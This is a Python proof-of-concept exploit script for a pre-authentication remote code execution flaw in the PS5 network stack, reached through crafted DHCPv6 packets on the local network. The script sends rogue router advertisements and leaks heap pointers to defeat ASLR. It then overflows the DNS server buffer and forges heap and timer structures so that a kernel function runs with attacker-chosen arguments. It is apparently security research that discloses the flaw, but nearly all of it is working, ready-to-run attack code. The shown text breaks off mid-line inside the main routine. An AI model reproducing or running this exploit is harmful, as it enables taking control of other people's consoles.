#!/usr/bin/env python3
"""
PS5 DHCPv6 Pre-Authentication Remote Code Execution — Proof of Concept

Demonstrates arbitrary function call with controlled arguments on a stock,
unjailbroken PlayStation 5 via crafted DHCPv6 packets from the local network.

The exploit chain:
  1. Router Advertisement → PS5 initiates DHCPv6
  2. Oversized Advertise  → ASLR bypass (leak libSceNet base address)
  3. Crafted Advertise     → DNS stack overflow → heap unlink →
     timer redirect → dispatcher → sceKernelSendNotificationRequest()

Result: attacker-controlled notification message displayed on the PS5 screen,
proving pre-auth RCE from the network. System remains stable after exploitation.

Vulnerabilities used:
  - Out-of-bounds read in IA_NA option parsing (ASLR bypass)
  - Stack buffer overflow in DNS server address processing (9 options overflow
    16-entry buffer via MOVBE indexed store)
  - Missing validation in NetPool_FreeChunk unlink (write-what-where)

Supports Linux and Windows. On Windows, install Scapy + Npcap for Router
Advertisements: pip install scapy

Usage:
    Linux:   sudo python3 poc.py --iface eth0
    Windows: python poc.py --ifindex 2

Then trigger "Test Internet Connection" on the PS5.

Tested on PS5 firmware 13.20.
"""

import argparse
import select
import socket
import struct
import subprocess
import sys
import time

IS_WINDOWS = sys.platform == 'win32'

# ─── DHCPv6 Protocol Constants ─────────────────────────────────────

DHCP6_SOLICIT   = 1
DHCP6_ADVERTISE = 2
DHCP6_REQUEST   = 3
DHCP6_REPLY     = 7

OPT_CLIENTID    = 1
OPT_SERVERID    = 2
OPT_IA_NA       = 3
OPT_IA_ADDR     = 5
OPT_STATUS      = 13
OPT_DNS_SERVERS = 23

DHCP6_CLIENT_PORT = 546
DHCP6_SERVER_PORT = 547

MSG_NAMES = {1: 'Solicit', 2: 'Advertise', 3: 'Request', 5: 'Renew',
             6: 'Rebind', 7: 'Reply', 8: 'Release'}

# ─── libSceNet Offsets per Firmware ─────────────────────────────────

from offsets import SCENET as FIRMWARE_OFFSETS

DEFAULT_FW = '13.20'
DS_OFF = 0x300

VERBOSE = False

def vprint(*args, **kwargs):
    """Print only when --verbose is active."""
    if VERBOSE:
        print(*args, **kwargs)


# ─── Helpers ───────────────────────────────────────────────────────

def dhcp6_option(opt_type, data):
    return struct.pack('>HH', opt_type, len(data)) + data

def dhcp6_msg(msg_type, txid, options):
    return bytes([msg_type]) + txid[:3] + options

def server_duid():
    return (b'\x00\x01\x00\x01'
            b'\x18\x00\x05\x00'
            b'\xDE\xAD\xBE\xEF\xCA\xFE')

def parse_dhcp6(data):
    if len(data) < 4:
        return None, None, {}
    opts = {}
    off = 4
    while off + 4 <= len(data):
        ot, ol = struct.unpack('>HH', data[off:off+4])
        off += 4
        if off + ol > len(data):
            break
        opts[ot] = data[off:off+ol]
        off += ol
    return data[0], data[1:4], opts

def extract_iaid(ia_na):
    return ia_na[:4] if ia_na and len(ia_na) >= 4 else b'\x00\x00\x00\x01'


# ─── Platform Abstraction ────────────────────────────────────────

_ifindex = None
_ifname = None
_scapy_iface = None
_scopeid = None   # IPv6 scope ID for socket ops (may differ from _ifindex on Windows)


def _resolve_scopeid_windows():
    """On Windows, the IPv6 scope ID (used by sockets) can differ from the
    adapter InterfaceIndex (used by Get-NetAdapter).  Discover it from the
    link-local address's %<scopeid> suffix or from Get-NetIPInterface."""
    global _scopeid

    # Method 1: get the %<id> from the link-local address
    for query in [
        (f'Get-NetIPAddress -InterfaceIndex {_ifindex} -AddressFamily IPv6 '
         f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'),
        (f'Get-NetIPAddress -InterfaceAlias "{_ifname}" -AddressFamily IPv6 '
         f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'),
    ]:
        try:
            r = subprocess.run(
                ['powershell', '-Command', f'({query}).IPAddress'],
                capture_output=True, check=False, text=True, timeout=5)
            addr = r.stdout.strip().split('\n')[0].strip()
            if addr and '%' in addr:
                _scopeid = int(addr.split('%')[1])
                return
        except (OSError, subprocess.SubprocessError):
            continue

    # Method 2: query the IPv6 interface index directly
    try:
        r = subprocess.run(
            ['powershell', '-Command',
             (f'(Get-NetIPInterface -InterfaceIndex {_ifindex} '
              f'-AddressFamily IPv6).ifIndex')],
            capture_output=True, check=False, text=True, timeout=5)
        val = r.stdout.strip()
        if val:
            _scopeid = int(val)
            return
    except (OSError, subprocess.SubprocessError):
        pass

    # Method 3: use getaddrinfo to resolve fe80::1%<ifname>
    try:
        infos = socket.getaddrinfo(
            f'fe80::1%{_ifname}', None, socket.AF_INET6)
        if infos:
            _scopeid = infos[0][4][3]  # (addr, port, flow, scopeid)
            return
    except OSError:
        pass

    # Fallback: assume they match (works on many setups)
    _scopeid = _ifindex


def resolve_interface(iface, ifindex=None):
    global _ifindex, _ifname, _scapy_iface, _scopeid

    if IS_WINDOWS:
        if ifindex is not None:
            _ifindex = ifindex
            try:
                r = subprocess.run(
                    ['powershell', '-Command',
                     (f'(Get-NetAdapter | Where-Object InterfaceIndex '
                      f'-eq {ifindex}).Name')],
                    capture_output=True, check=False, text=True, timeout=5)
                name = r.stdout.strip()
                _ifname = name if name else iface
            except (OSError, subprocess.SubprocessError):
                _ifname = iface
        else:
            _ifname = iface
            try:
                r = subprocess.run(
                    ['powershell', '-Command',
                     f'(Get-NetAdapter -Name "{iface}").InterfaceIndex'],
                    capture_output=True, check=False, text=True, timeout=5)
                idx = r.stdout.strip()
                if idx:
                    _ifindex = int(idx)
            except (OSError, subprocess.SubprocessError):
                pass
            if _ifindex is None:
                try:
                    _ifindex = socket.if_nametoindex(iface)
                except OSError:
                    try:
                        _ifindex = int(iface)
                    except ValueError:
                        print(f'[-] Cannot resolve interface "{iface}".')
                        print('    Use --ifindex N (from Get-NetAdapter)')
                        sys.exit(1)

        # Resolve the IPv6 scope ID (may differ from InterfaceIndex)
        _resolve_scopeid_windows()

        try:
            from scapy.arch.windows import get_windows_if_list
            for i in get_windows_if_list():
                if i.get('index') == _ifindex or i.get('name') == _ifname:
                    _scapy_iface = i.get('name', _ifname)
                    break
        except (ImportError, OSError):
            _scapy_iface = _ifname

        print(f'  [*] Interface: {_ifname} (index={_ifindex}, '
              f'scopeid={_scopeid})')
        if _scopeid != _ifindex:
            vprint(f'  [NET] NOTE: IPv6 scope ID ({_scopeid}) differs from '
                   f'adapter index ({_ifindex}) — using scope ID for sockets')
    else:
        _ifname = iface
        _ifindex = socket.if_nametoindex(iface)
        _scopeid = _ifindex
        _scapy_iface = iface


def get_interface_ipv6():
    if IS_WINDOWS:
        for query in [
            (f'Get-NetIPAddress -InterfaceIndex {_ifindex} -AddressFamily IPv6 '
             f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'),
            (f'Get-NetIPAddress -InterfaceAlias "{_ifname}" -AddressFamily IPv6 '
             f'| Where-Object {{ $_.PrefixOrigin -eq "WellKnown" }}'),
        ]:
            try:
                r = subprocess.run(
                    ['powershell', '-Command', f'({query}).IPAddress'],
                    capture_output=True, check=False, text=True, timeout=5)
                addr = r.stdout.strip().split('\n')[0].strip()
                if addr and addr.startswith('fe80'):
                    return addr
            except (OSError, subprocess.SubprocessError):
                continue
    else:
        try:
            r = subprocess.run(
                ['ip', '-6', 'addr', 'show', 'dev', _ifname, 'scope', 'link'],
                capture_output=True, check=False, text=True, timeout=5)
            for line in r.stdout.split('\n'):
                line = line.strip()
                if line.startswith('inet6 '):
                    return line.split()[1].split('/')[0]
        except (OSError, subprocess.SubprocessError):
            pass
    return None


_mac_cache = None

def get_mac_address():
    global _mac_cache
    if _mac_cache is not None:
        return _mac_cache
    if IS_WINDOWS:
        for query in [
            f'(Get-NetAdapter | Where-Object InterfaceIndex -eq {_ifindex}).MacAddress',
            f'(Get-NetAdapter -Name "{_ifname}").MacAddress',
        ]:
            try:
                r = subprocess.run(
                    ['powershell', '-Command', query],
                    capture_output=True, check=False, text=True, timeout=5)
                mac_str = r.stdout.strip().replace('-', ':')
                if mac_str and len(mac_str) >= 17:
                    _mac_cache = bytes.fromhex(mac_str.replace(':', ''))
                    return _mac_cache
            except (ValueError, OSError, subprocess.SubprocessError):
                continue
        import uuid
        _mac_cache = uuid.getnode().to_bytes(6, 'big')
        return _mac_cache
    else:
        try:
            with open(f'/sys/class/net/{_ifname}/address') as f:
                _mac_cache = bytes.fromhex(f.read().strip().replace(':', ''))
        except FileNotFoundError:
            import uuid
            _mac_cache = uuid.getnode().to_bytes(6, 'big')
        return _mac_cache


def create_socket():
    s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    if IS_WINDOWS:
        ll_addr = get_interface_ipv6()
        if ll_addr:
            # Strip %<zone> suffix — Python's bind takes scope as the 4th tuple element
            bare_addr = ll_addr.split('%')[0] if '%' in ll_addr else ll_addr
            vprint(f'  [SOCK] Binding [{bare_addr}]:{DHCP6_SERVER_PORT} '
                   f'scopeid={_scopeid}')
            s.bind((bare_addr, DHCP6_SERVER_PORT, 0, _scopeid))
        else:
            vprint(f'  [SOCK] No link-local found, binding [::]:{DHCP6_SERVER_PORT}')
            s.bind(('::', DHCP6_SERVER_PORT))
    else:
        s.bind(('::', DHCP6_SERVER_PORT))
        try:
            s.setsockopt(socket.SOL_SOCKET, 25, _ifname.encode() + b'\x00')
        except OSError:
            pass

    mreq = socket.inet_pton(socket.AF_INET6, 'ff02::1:2')
    mreq += struct.pack('@I', _scopeid)
    try:
        s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_JOIN_GROUP, mreq)
        vprint(f'  [SOCK] Joined multicast ff02::1:2 on scopeid={_scopeid}')
    except OSError as e:
        print(f'  [!] Warning: multicast join failed: {e}')

    return s, _scopeid


_ra_count = 0

def send_ra():
    global _ra_count
    _ra_count += 1
    mac = get_mac_address()

    ra = struct.pack('>BBH', 134, 0, 0) + struct.pack('>BBH', 64, 0xC8, 1800)
    ra += struct.pack('>II', 0, 0)
    ra += struct.pack('BB', 3, 4) + struct.pack('BB', 64, 0xC0)
    ra += struct.pack('>II', 7200, 3600) + struct.pack('>I', 0)
    ra += b'\x20\x01\x0d\x20' + b'\x00' * 12
    ra += struct.pack('BB', 1, 1) + mac

    if IS_WINDOWS:
        try:
            from scapy.all import (
                Ether,
                ICMPv6ND_RA,
                ICMPv6NDOptPrefixInfo,
                ICMPv6NDOptSrcLLAddr,
                IPv6,
                sendp,
            )
            pkt = (Ether(dst='33:33:00:00:00:01') /
                   IPv6(dst='ff02::1', hlim=255) /
                   ICMPv6ND_RA(M=1, O=1, prf=1, routerlifetime=1800) /
                   ICMPv6NDOptPrefixInfo(
                       prefixlen=64, L=1, A=1,
                       validlifetime=7200, preferredlifetime=3600,
                       prefix='2001:0d20::') /
                   ICMPv6NDOptSrcLLAddr(
                       lladdr=':'.join(f'{b:02x}' for b in mac)))
            sendp(pkt, iface=_scapy_iface, verbose=False)
            vprint(f'  [RA#{_ra_count}] Sent via Scapy to ff02::1 on {_scapy_iface} '
                   f'(M=1 O=1 prefix=2001:0d20::/64 mac={":".join(f"{b:02x}" for b in mac)})')
        except ImportError:
            print('[!] Scapy not installed — cannot send RA.')
            print('    pip install scapy  +  Npcap from npcap.com')
            print('    Trigger "Test Internet Connection" anyway.')
            return False
        except OSError as e:
            print(f'[!] RA send failed: {e}')
            return False
    else:
        try:
            s = socket.socket(socket.AF_INET6, socket.SOCK_RAW,
                              socket.IPPROTO_ICMPV6)
            s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_HOPS, 255)
            s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_UNICAST_HOPS, 255)
            s.setsockopt(socket.SOL_SOCKET, 25, _ifname.encode() + b'\x00')
            dest = socket.getaddrinfo('ff02::1', None, socket.AF_INET6,
                                       socket.SOCK_RAW, 0, 0)[0][4]
            s.sendto(ra, (dest[0], dest[1], dest[2], _scopeid))
            s.close()
            vprint(f'  [RA#{_ra_count}] Sent {len(ra)}B ICMPv6 RA to ff02::1%{_ifname} '
                   f'(M=1 O=1 prefix=2001:0d20::/64 mac={":".join(f"{b:02x}" for b in mac)})')
        except PermissionError:
            print('[!] Raw socket denied. Run with sudo.')
            sys.exit(1)
        except OSError as e:
            print(f'[!] RA send failed: {e}')
            return False
    return True


def send_pkt(sock, pkt, dst, ifidx):
    try:
        sock.sendto(pkt, (dst, DHCP6_CLIENT_PORT, 0, ifidx))
        vprint(f'  [SEND] {len(pkt)}B → [{dst}]:{DHCP6_CLIENT_PORT}%{ifidx}')
    except OSError:
        try:
            sock.sendto(pkt, ('ff02::1', DHCP6_CLIENT_PORT, 0, ifidx))
            vprint(f'  [SEND] {len(pkt)}B → [ff02::1]:{DHCP6_CLIENT_PORT}%{ifidx} (fallback)')
        except OSError as e:
            print(f'[!] Send failed: {e}')


def wait_msg(sock, types, timeout=30, ra_interval=0):
    """Wait for a DHCPv6 message of the given type(s).

    If ra_interval > 0, re-send Router Advertisements every ra_interval
    seconds while waiting (keeps the PS5 trying DHCPv6).
    """
    deadline = time.time() + timeout
    next_ra = (time.time() + ra_interval) if ra_interval > 0 else None
    type_names = ', '.join(MSG_NAMES.get(t, str(t)) for t in types)
    vprint(f'  [WAIT] Listening for {type_names} (timeout={timeout}s'
           f'{f", RA every {ra_interval}s" if ra_interval else ""})')
    while time.time() < deadline:
        # Periodic RA resend
        if next_ra and time.time() >= next_ra:
            vprint(f'  [WAIT] No {type_names} yet — re-sending RA')
            send_ra()
            next_ra = time.time() + ra_interval

        rem = deadline - time.time()
        if rem <= 0:
            break
        if IS_WINDOWS:
            sock.settimeout(max(0.001, min(rem, 0.1)))
            try:
                data, addr = sock.recvfrom(4096)
            except TimeoutError:
                continue
            except OSError:
                continue
        else:
            ready, _, _ = select.select([sock], [], [], max(0.001, min(rem, 0.1)))
            if not ready:
                continue
            try:
                data, _, _, addr = sock.recvmsg(4096, 1024)
            except OSError:
                continue

        src = addr[0] if isinstance(addr, tuple) else addr
        mt, txid, opts = parse_dhcp6(data)
        name = MSG_NAMES.get(mt, f'type={mt}')
        txid_hex = txid.hex() if txid else '???'
        if mt in types:
            vprint(f'  [RECV] {name} from {src} txid={txid_hex} '
                   f'({len(data)}B, {len(opts)} opts)')
            return mt, txid, opts, src
        else:
            vprint(f'  [RECV] {name} from {src} txid={txid_hex} (ignored, want {type_names})')
    vprint(f'  [WAIT] Timed out waiting for {type_names}')
    return None, None, None, None


def ping_alive(ip, timeout=2):
    try:
        if IS_WINDOWS:
            r = subprocess.run(
                ['ping', '-n', '1', '-w', str(timeout * 1000), ip],
                capture_output=True, check=False, timeout=timeout + 2)
        else:
            r = subprocess.run(
                ['ping', '-c', '1', '-W', str(timeout), ip],
                capture_output=True, check=False, timeout=timeout + 1)
        return r.returncode == 0
    except OSError:
        return False


# ─── Exchange 1: ASLR Bypass ──────────────────────────────────────

def load_offsets(fw_version):
    if fw_version not in FIRMWARE_OFFSETS:
        print(f'[-] Unknown firmware {fw_version}. '
              f'Known: {", ".join(FIRMWARE_OFFSETS)}')
        sys.exit(1)
    return FIRMWARE_OFFSETS[fw_version]


def craft_oob_advertise(txid, cid, iaid):
    cid_opt = dhcp6_option(OPT_CLIENTID, cid)
    sid_opt = dhcp6_option(OPT_SERVERID, server_duid())
    non_pad = 4 + len(cid_opt) + len(sid_opt) + 4 + 4 + 8 + 4 + 4 + 8
    pad_data = max(2044 - non_pad, 0)
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', 0xFFFF, pad_data) + b'\x00' * pad_data
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8\x00\x00\x00\x00'
    return dhcp6_msg(DHCP6_ADVERTISE, txid,
                     cid_opt + sid_opt + dhcp6_option(OPT_IA_NA, ia_data))

def craft_short_reply(txid, cid, iaid, lifetime=3):
    ia_data = iaid + struct.pack('>II', 1, 2)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', max(lifetime - 1, 1), lifetime)
    opts = dhcp6_option(OPT_CLIENTID, cid)
    opts += dhcp6_option(OPT_SERVERID, server_duid())
    opts += dhcp6_option(OPT_IA_NA, ia_data)
    opts += dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    return dhcp6_msg(DHCP6_REPLY, txid, opts)

def extract_ia_addr(opts):
    ia = opts.get(OPT_IA_NA, b'')
    pos = 12
    while pos + 4 <= len(ia):
        st = struct.unpack('>H', ia[pos:pos+2])[0]
        sl = struct.unpack('>H', ia[pos+2:pos+4])[0]
        if st == OPT_IA_ADDR and sl >= 24:
            return ia[pos+4:pos+20], struct.unpack('>I', ia[pos+20:pos+24])[0], \
                   struct.unpack('>I', ia[pos+24:pos+28])[0]
        pos += 4 + sl
    return None, 0, 0

def derive_N(addr, pref, valid, fw):
    vprint(f'  [LEAK] Raw IA_ADDR bytes: {addr.hex()}')
    vprint(f'  [LEAK] Preferred lifetime (raw): 0x{pref:08x}  '
           f'Valid lifetime (raw): 0x{valid:08x}')

    fd_lo = struct.unpack('<I', addr[12:16])[0]
    fd_hi = struct.unpack('<I', struct.pack('>I', pref))[0]
    fd = (fd_hi << 32) | fd_lo
    bk_lo = struct.unpack('<I', struct.pack('>I', valid))[0]
    bk = (fd_hi << 32) | bk_lo

    vprint(f'  [LEAK] fd = 0x{fd:016x}  bk = 0x{bk:016x}')

    n_lo, n_hi = fw['n_range']
    align = fw['n_align']
    ps = fw['pool_start']
    pe = fw['pool_end']
    std_hdr = fw['buf_hdr']

    # Scan all aligned buf_hdr offsets where both bk and fd land in the pool.
    remainder = bk % align
    candidates = []
    for buf_hdr in range(remainder, pe, align):
        if buf_hdr < ps:
            continue
        N = bk - buf_hdr
        if not (n_lo <= N <= n_hi):
            continue
        fd_off = fd - N
        if ps <= fd_off <= pe:
            before = buf_hdr < std_hdr
            dist = abs(buf_hdr - std_hdr)
            candidates.append((before, dist, N, fd_off, buf_hdr))

    if candidates:
        candidates.sort()
        for i, (bf, d, n, fo, bh) in enumerate(candidates):
            tag = '*' if i == 0 else ' '
            vprint(f'  [LEAK] {tag} candidate: N=0x{n:x}  buf_hdr=0x{bh:x}'
                   f'  fd_off=0x{fo:x}  dist=0x{d:x}'
                   f'{"  (before std)" if bf else ""}')
        _, _, N, fd_off, buf_hdr = candidates[0]
        if len(candidates) > 1:
            print(f'  [LEAK] {len(candidates)} candidates — '
                  f'picked buf_hdr=0x{buf_hdr:x} (dist=0x{candidates[0][1]:x})')
        vprint(f'  [LEAK] VALID: N=0x{N:x}  fd_off=0x{fd_off:x}'
               f'  (buf_hdr=0x{buf_hdr:x})')
        return N, buf_hdr

    vprint(f'  [LEAK] REJECT: no candidate produced valid N '
           f'(bk=0x{bk:x} fd=0x{fd:x})')
    return None, 0


# ─── Exchange 2: Code Execution ───────────────────────────────────

def craft_exploit(N, actual_buf_hdr, txid, cid, iaid, message, fw):
    TMR6 = N + fw['timer_mgr']
    BUF  = N + actual_buf_hdr + 0x28
    DISP = N + fw['dispatcher']
    FUNC = N + fw['sendnotif']
    STRUCT_PTR = BUF + DS_OFF

    opt_cid = dhcp6_option(OPT_CLIENTID, cid)
    opt_sid = dhcp6_option(OPT_SERVERID, server_duid())
    ia_data = iaid + struct.pack('>II', 3600, 5400)
    ia_data += struct.pack('>HH', OPT_IA_ADDR, 24)
    # Global-unicast IA_ADDR (2001:db8::1). 14.00's dhcp6_recv OPT_IA_ADDR accept
    # gate requires (addr[0] & 0xe0) == 0x20; a link-local fe80:: is rejected, so
    # the PS5 never accepts the lease, never re-arms the timer, and the spliced
    # dispatcher never fires. Matches the global address craft_oob_advertise and
    # craft_short_reply already use.
    ia_data += b'\x20\x01\x0d\xb8' + b'\x00' * 12 + b'\x00\x00\x00\x01'
    ia_data += struct.pack('>II', 300, 600)
    opt_ia = dhcp6_option(OPT_IA_NA, ia_data)
    opt_st = dhcp6_option(OPT_STATUS, struct.pack('>H', 0))
    std_opts = opt_cid + opt_sid + opt_ia + opt_st
    pos = 4 + len(std_opts)

    pad_len = (8 - (pos % 8)) % 8
    opt_pad = dhcp6_option(0x7FFC, b'\x00' * max(pad_len - 4, 0)) \
              if pad_len >= 4 else b''
    pos += len(opt_pad)

    chunk_off = pos + 4
    CHUNK = BUF + chunk_off
    FAKE_USER = CHUNK + 0x18

    t1_off = chunk_off + 56 + 4
    T1 = BUF + t1_off
    nt_off = t1_off + 48 + 4
    NT = BUF + nt_off

    fake_chunk = struct.pack('<QQ', TMR6 - 8, T1)
    fake_chunk += struct.pack('<II', 0, 0)
    fake_chunk += struct.pack('<Q', BUF + 0x600)
    fake_chunk += struct.pack('<Q', BUF + 0x700)
    fake_chunk += struct.pack('<II', 0, 0)
    fake_chunk += b'\x00' * 8
    assert len(fake_chunk) == 56

    timer1 = bytearray(48)
    struct.pack_into('<Q', timer1, 8, NT)
    struct.pack_into('<Q', timer1, 16, 0)
    struct.pack_into('<Q', timer1, 24, DISP)
    struct.pack_into('<Q', timer1, 32, STRUCT_PTR)

    null_tmr = bytearray(48)
    struct.pack_into('<Q', null_tmr, 16, 0xFFFFFFFFFFFFFFFF)

    opt_chunk = dhcp6_option(0x7FFD, fake_chunk)
    opt_t1 = dhcp6_option(0x7FFE, bytes(timer1))
    opt_nt = dhcp6_option(0x7FF0, bytes(null_tmr))

    dns_opts = b''
    for i in range(9):
        if i < 8:
            s1 = (b'\x20\x01\x0d\x20' + struct.pack('>H', i + 1) +
                  b'\x00' * 8 + b'\x00\x01')
            s2 = b'\x00' * 16
        else:
            s1 = (b'\x20\x01\x0d\xb8' + struct.pack('>H', 9) +
                  b'\x00' * 8 + b'\x00\x01')
            lo = FAKE_USER & 0xFFFFFFFF
            hi = (FAKE_USER >> 32) & 0xFFFFFFFF
            s2 = struct.pack('>II', lo, hi) + b'\x00' * 8
        dns_opts += dhcp6_option(OPT_DNS_SERVERS, s1 + s2)

    base_opts = std_opts + opt_pad + opt_chunk + opt_t1 + opt_nt + dns_opts
    base_len = 4 + len(base_opts)
    target_len = DS_OFF + 0x210 + 8
    ext_needed = target_len - base_len
    opt_ext = dhcp6_option(0x7FF1, b'\x00' * (ext_needed - 4)) \
              if ext_needed > 4 else b''

    pkt = bytearray(dhcp6_msg(DHCP6_ADVERTISE, txid, base_opts + opt_ext))

    msg = message.encode() + b'\x00'
    pkt[DS_OFF:DS_OFF + len(msg)] = msg

    struct.pack_into('<I', pkt, DS_OFF + 0x1c0, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x1d4, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x1e8, 0)
    struct.pack_into('<I', pkt, DS_OFF + 0x200, 1)
    struct.pack_into('<I', pkt, DS_OFF + 0x204, 3)
    struct.pack_into('<Q', pkt, DS_OFF + 0x208, FUNC)

    return bytes(pkt)


# ─── Main ─────────────────────────────────────────────────────────

def main():
    if IS_WINDOWS:
        default_iface = 'Ethernet'
    else:
        default_iface = 'eth0'

    parser = argparse.ArgumentParser(
        description='PS5 DHCPv6 Pre-Auth RCE Proof of Concept')
    parser.add_argument('--iface', default=default_iface,
                        help=f'Network interface name (default: {default_iface}). '
                             f'On Windows use the adapter alias e.g. "Ethernet 7"')
    parser.add_argument('--ifindex', type=int, default=None,
                        help='Interface index (Windows: from Get-NetAdapter, '
                             'bypasses name resolution)')
    parser.add_argument('--firmware', default=DEFAULT_FW,
                        help=f'PS5 firmware version (default: {DEFAULT_FW}, '
                             f'available: {", ".join(FIRMWARE_OFFSETS)})')
    parser.add_argument('--message', default='DHCPv6 RCE - Pre-Auth Network Only',
                        help='Notification message to display on PS5 screen')
    parser.add_argument('-v', '--verbose', action='store_true',
                        help='Verbose output: log every packet, RA send, '
                             'leak derivation, and timing')
    parser.add_argument('--ra-interval', type=int, default=2,
                        help='Seconds between RA resends while waiting for '
                             'Solicit (default: 2, 0=disable)')
    parser.add_argument('--leak-only', action='store_true',
                        help='Stop after Exchange 1 (OOB read test). '
                             'Prints raw leaked bytes without needing valid '
                             'firmware offsets. Use to test if a new firmware '
                             'is vulnerable to the OOB read.')
    args = parser.parse_args()

    global VERBOSE
    VERBOSE = args.verbose

    fw = load_offsets(args.firmware)

    print('=' * 64)
    print('  PS5 DHCPv6 Pre-Authentication Remote Code Execution')
    print(f'  Firmware {args.firmware} | '
          f'{"Windows" if IS_WINDOWS else "Linux"} | '
          f'No jailbreak required')
    print('=' * 64)

    resolve_interface(args.iface, args.ifindex)

    ll = get_interface_ipv6()
    vprint(f'  [NET] Interface: {_ifname} (index={_ifindex})')
    vprint(f'  [NET] Link-local IPv6: {ll or "NONE — this may prevent DHCPv6 binding"}')
    vprint(f'  [NET] Firmware offsets: {", ".join(f"{k}=0x{v:x}" if isinstance(v, int) else f"{k}={v}" for k, v in fw.items())}')

    sock, ifidx = create_socket()

    ra_iv = args.ra_interval
    print('[*] Sending initial Router Advertisement...')
    ra_ok = send_ra()
    if not ra_ok:
        print('[!] Initial RA failed — the PS5 may not start DHCPv6.')
        print('    You can still trigger "Test Internet Connection" manually.')
    else:
        print(f'[+] RA sent (will resend every {ra_iv}s while waiting)'
              if ra_iv > 0 else '[+] RA sent')

    print('\n>>> Trigger "Test Internet Connection" on the PS5 <<<\n')

    # ── Exchange 1: ASLR Bypass ────────────────────────────────────
    N = None
    for attempt in range(15):
        print(f'[*] Exchange 1 — attempt {attempt + 1}/15: waiting for Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=30 if attempt == 0 else 12,
                                       ra_interval=ra_iv)
        if not txid:
            print(f'[!] No Solicit received (attempt {attempt + 1})')
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
        print(f'[+] Got Solicit from {src} (IAID={iaid.hex()}, '
              f'CID={cid[:8].hex()}{"..." if len(cid) > 8 else ""})')

        oob_pkt = craft_oob_advertise(txid, cid, iaid)
        vprint(f'  [SEND] OOB Advertise ({len(oob_pkt)}B) to {src}')
        send_pkt(sock, oob_pkt, src, ifidx)

        _, rt, ro, rs = wait_msg(sock, [DHCP6_REQUEST], timeout=5)
        if not rt:
            print('[!] No Request received — PS5 may have ignored our Advertise')
            continue

        addr, pref, valid = extract_ia_addr(ro)
        if not addr:
            print('[!] Request has no IA_ADDR — cannot extract leak')
            vprint(f'  [DBG] IA_NA raw: {ro.get(OPT_IA_NA, b"(missing)").hex()}')
            continue

        if args.leak_only:
            fd_lo = struct.unpack('<I', addr[12:16])[0]
            fd_hi = struct.unpack('<I', struct.pack('>I', pref))[0]
            bk_lo = struct.unpack('<I', struct.pack('>I', valid))[0]
            fd_val = (fd_hi << 32) | fd_lo
            bk_val = (fd_hi << 32) | bk_lo
            print(f'  [LEAK] Raw IA_ADDR bytes: {addr.hex()}')
            print(f'  [LEAK] pref=0x{pref:08x} valid=0x{valid:08x}')
            print(f'  [LEAK] fd = 0x{fd_val:016x}')
            print(f'  [LEAK] bk = 0x{bk_val:016x}')
            if fd_val > 0x100000000 and bk_val > 0x100000000:
                print('  [+] OOB READ CONFIRMED — heap pointers leaked!')
                delta = fd_val - bk_val if fd_val > bk_val else bk_val - fd_val
                print(f'  [+] fd-bk delta = 0x{delta:x}')
            elif fd_val == 0 and bk_val == 0:
                print('  [-] No leak — zeroed data (may be patched or wrong heap state)')
            else:
                print('  [?] Unexpected values — may need more attempts')
            cycle_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                     extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=2)
            send_pkt(sock, cycle_pkt, rs, ifidx)
            continue

        N, actual_buf_hdr = derive_N(addr, pref, valid, fw)
        if N is None:
            print('[!] Leak rejected — sending short Reply to cycle heap state')
            vprint('  [HEAP] Replying with 1s lease to free/realloc PS5 buffers')
            cycle_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                     extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=1)
            send_pkt(sock, cycle_pkt, rs, ifidx)
            continue

        print(f'[+] ASLR bypass: libSceNet base = 0x{N:x}')
        reply_pkt = craft_short_reply(rt, ro.get(OPT_CLIENTID, b''),
                 extract_iaid(ro.get(OPT_IA_NA, b'')), lifetime=2)
        vprint(f'  [SEND] Short Reply ({len(reply_pkt)}B, lifetime=2s) to {rs}')
        send_pkt(sock, reply_pkt, rs, ifidx)
        print('[*] Sent short lease (2s) — waiting for re-solicit...')
        break

    if args.leak_only:
        print('\n[*] Leak-only mode — skipping Exchange 2')
        print(f'[*] Ran {min(attempt + 1, 15)} OOB attempts')
        sock.close()
        return 0

    if N is None:
        print('[-] ASLR bypass failed')
        sock.close()
        return 1

    # ── Exchange 2: Code Execution ─────────────────────────────────
    print(f'\n[*] Preparing exploit payload (N=0x{N:x}, buf=N+0x{actual_buf_hdr + 0x28:x})...')

    for attempt in range(8):
        if attempt == 2:
            print('\n>>> Trigger "Test Internet Connection" again <<<\n')

        print(f'[*] Exchange 2 — attempt {attempt + 1}/8: waiting for Solicit...')
        _, txid, opts, src = wait_msg(sock, [DHCP6_SOLICIT],
                                       timeout=15 if attempt == 0 else 10,
                                       ra_interval=ra_iv)
        if not txid:
            print(f'[!] No Solicit received (attempt {attempt + 1})')
            send_ra()
            continue

        cid = opts.get(OPT_CLIENTID, b'')
        iaid = extract_iaid(opts.get(OPT_IA_NA, b''))
        print(f'[+] Got Solicit from {src}')

        pkt = craft_exploit(N, actual_buf_hdr, txid, cid, iaid, args.message, fw)
        vprint(f'  [SEND] Exploit Advertise ({len(pkt)}B) to {src}')
        vprint(f'  [SEND] Payload targets: timer_mgr=N+0x{fw["timer_mgr"]:x}, '
